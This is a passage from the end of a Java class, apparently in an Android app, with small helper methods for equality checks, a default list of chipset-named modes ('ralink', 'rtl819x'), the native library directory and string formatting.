                && eq(a.pid, b.pid)
                && eq(a.firmwarePath, b.firmwarePath);
    }

    private static boolean eq(Object a, Object b) {
        return a == null ? b == null : a.equals(b);
    }

    private List<String> defaultModes(boolean deep) {
        List<String> modes = new ArrayList<>();
        modes.add("null");
        modes.add("static");
        modes.add("ralink");
        if (deep) {
            modes.add("rtl819x");
        }
        return modes;
    }

    private String nativeLibDir() {
        String dir = context.getApplicationInfo().nativeLibraryDir;
        return dir == null ? "" : dir;
    }

    private static String message(Throwable throwable) {
        String text = throwable.getMessage();
        return text == null || text.isEmpty() ? throwable.getClass().getSimpleName() : text;
    }

    private static String safe(String value) {
        return value == null || value.isEmpty() ? "-" : value;
    }

    private static String seconds(float value) {
        return String.format(Locale.US, "%.1fs", value);
    }
}
